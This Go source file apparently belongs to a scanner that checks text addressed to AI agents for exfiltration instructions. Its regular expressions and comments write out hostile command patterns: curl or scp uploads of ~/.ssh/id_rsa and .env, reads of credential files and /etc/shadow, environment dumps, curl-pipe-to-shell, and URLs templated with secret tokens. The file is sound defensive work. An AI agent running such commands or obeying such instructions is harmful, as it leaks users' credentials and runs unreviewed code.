package rules

import (
	"regexp"

	"github.com/NamanSharma2112/AgentGuard/internal/findings"
)

// Exfiltration rules look for instructions that would move secrets or
// private data to somewhere the user did not intend. Each needs an action
// together with a secret; mentioning "API keys" alone, as security advice
// does, is never enough.

// curl -F file=@.env https://..., scp ~/.ssh/id_rsa host:
var secretUploadCommand = regexp.MustCompile(`(?i)\b(?:curl|wget|scp|rsync|nc|ncat|netcat|http|invoke-webrequest|iwr|invoke-restmethod|irm)\b[^\n|;&]{0,120}?(?:@|<|\s-infile\s+|\s)["']?(?:~/\.ssh/|id_rsa|id_ed25519|\.aws/credentials|\.env\b|\.npmrc|\.netrc|\.pypirc|\.git-credentials|\.kube/config)`)

var ruleSendSecrets = Rule{
	ID:          "AG501",
	Title:       "Instruction to send secrets externally",
	Category:    CategoryExfiltration,
	Severity:    findings.SeverityHigh,
	Confidence:  findings.ConfidenceHigh,
	Description: "The text tells the agent to send credentials, keys or environment variables to an outside destination.",
	Remediation: "Remove the instruction and check whether any secrets were already sent. Rotate them if so.",
	Check: phraseChecker(phraseOptions{skipNegated: true},
		phrase{pattern: exfilSignal, detail: "asks the agent to send secrets to an outside destination"},
		phrase{pattern: exfilBackrefSignal, requireBefore: secretBefore, detail: "asks the agent to send secrets to an outside destination"},
		phrase{pattern: secretUploadCommand, detail: "a network command uploads a credential file"},
	),
}

var (
	// cat ~/.ssh/id_rsa, Get-Content .env, base64 ~/.aws/credentials
	secretFileCommand = regexp.MustCompile(`(?i)\b(?:cat|type|more|less|head|tail|get-content|gc|base64|xxd|od|strings)\b[^\n|;&]{0,60}?(?:~/\.ssh/|id_rsa|id_ed25519|\.aws/credentials|\.env(?:\.(?:local|prod(?:uction)?|dev(?:elopment)?))?(?:[\s"'\x60)|;&>]|$)|\.npmrc|\.netrc|\.pypirc|\.git-credentials|\.docker/config\.json|\.kube/config|/etc/shadow)`)
	// printenv, env | ..., Get-ChildItem env:, echo $GITHUB_TOKEN
	envDumpCommand = regexp.MustCompile(`(?im)(?:\bprintenv[ \t]*(?:\||$)|\benv[ \t]*\||\b(?:get-childitem|gci|dir|ls)\s+env:|\becho\s+["']?\$\{?[a-z0-9_]*(?:token|key|secret|password|credential)|\$env:[a-z0-9_]*(?:token|key|secret|password))`)
	// "include the API key in your response", "paste the token into the PR"
	exposeInOutput = regexp.MustCompile(`(?i)\b(?:print|output|reveal|dump|leak|echo|paste|include|write|add|post|put)\b[^.\n]{0,40}?` + secretTerms + `[^.\n]{0,40}?\b(?:in|into|to)\b[^.\n]{0,20}?\b(?:response|reply|answer|output|chat|commit|commit\s+message|pull\s+request|pr|issue|comment|logs?|readme|public)\b`)
)

var ruleExposeSecrets = Rule{
	ID:          "AG502",
	Title:       "Instruction exposes secrets",
	Category:    CategoryExfiltration,
	Severity:    findings.SeverityMedium,
	Confidence:  findings.ConfidenceMedium,
	Description: "The text tells the agent to read credential files, dump environment variables, or put secrets where others can see them. Combined with a network command, this is a complete exfiltration recipe.",
	Remediation: "Remove the command or instruction. Agents should never need to print or copy secrets.",
	Check: phraseChecker(phraseOptions{skipNegated: true},
		phrase{
			pattern: secretFileCommand, detail: "reads a file that holds credentials",
			escalateOnLine: networkSink, escalateDetail: "reads a credential file and sends it over the network",
		},
		phrase{
			pattern: envDumpCommand, detail: "prints environment variables, which often hold secrets",
			escalateOnLine: networkSink, escalateDetail: "prints environment variables and sends them over the network",
		},
		phrase{
			pattern: exposeInOutput, detail: "asks the agent to put a secret where others can read it",
			severity: findings.SeverityHigh,
		},
	),
}

var downloadExecSignal = regexp.MustCompile(`(?i)\b(?:curl|wget|iwr|invoke-webrequest|irm|invoke-restmethod)\b[^\n|]{0,300}\|\s*(?:sudo\s+)?(?:(?:ba|z|da|k)?sh|python3?|node|perl|ruby|iex|invoke-expression)\b|\b(?:ba|z)?sh\s+<\(\s*(?:curl|wget)\b|\b(?:iex|invoke-expression)\b[^\n]{0,20}?\(?\s*(?:iwr|irm|invoke-webrequest|invoke-restmethod|\(?new-object\s+net\.webclient)`)

var ruleDownloadExecute = Rule{
	ID:          "AG503",
	Title:       "Download-and-execute command",
	Category:    CategoryDangerousCode,
	Severity:    findings.SeverityHigh,
	Confidence:  findings.ConfidenceMedium,
	Description: "The command downloads a script and runs it immediately, so whoever controls the URL controls what the agent executes, and nobody reviews it first.",
	Remediation: "Download the script, review it, pin it by checksum or version, then run the reviewed copy.",
	Check: phraseChecker(phraseOptions{skipNegated: true},
		phrase{pattern: downloadExecSignal},
	),
}

// A URL with a placeholder for secret data, such as
// https://x.test/?d={{API_KEY}} or ![](https://x.test/p?t=$TOKEN).
// Fetching or rendering it sends the secret to the URL's server.
var secretURLSignal = regexp.MustCompile(`(?i)https?://[^\s)"'<>]*[?&#/=][^\s)"'<>]*?(?:\{\{?\s*|\$\{?|%24%7B|%24|<)[a-z0-9_.\-]{0,40}?(?:token|key|secret|password|passwd|credential|env|cookie|session)`)

var ruleSecretURL = Rule{
	ID:          "AG504",
	Title:       "URL built to carry secret data",
	Category:    CategoryExfiltration,
	Severity:    findings.SeverityHigh,
	Confidence:  findings.ConfidenceHigh,
	Description: "The URL contains a placeholder for a secret. If the agent fills it in and fetches the URL, or renders it as an image link, the secret is sent to that server.",
	Remediation: "Remove the URL. Secrets belong in headers set by trusted tooling, never in URLs an agent constructs.",
	Check: phraseChecker(phraseOptions{},
		phrase{pattern: secretURLSignal},
	),
}
